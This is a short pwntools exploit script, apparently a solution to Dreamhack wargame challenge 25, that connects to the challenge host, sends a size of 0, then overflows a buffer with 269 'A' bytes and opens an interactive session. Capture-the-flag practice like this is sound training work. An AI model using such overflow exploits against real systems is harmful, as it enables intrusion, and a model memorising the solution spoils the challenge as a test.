# https://dreamhack.io/wargame/challenges/25

from pwn import *

p = remote("host3.dreamhack.games", 19330)

try :
    p.recvuntil(b'Size: ')

    p.sendline(b'0')

    if p.recvn(6) == b'Data: ':
        p.sendline(b'A' * 269)

    p.interactive()
finally:
    p.close()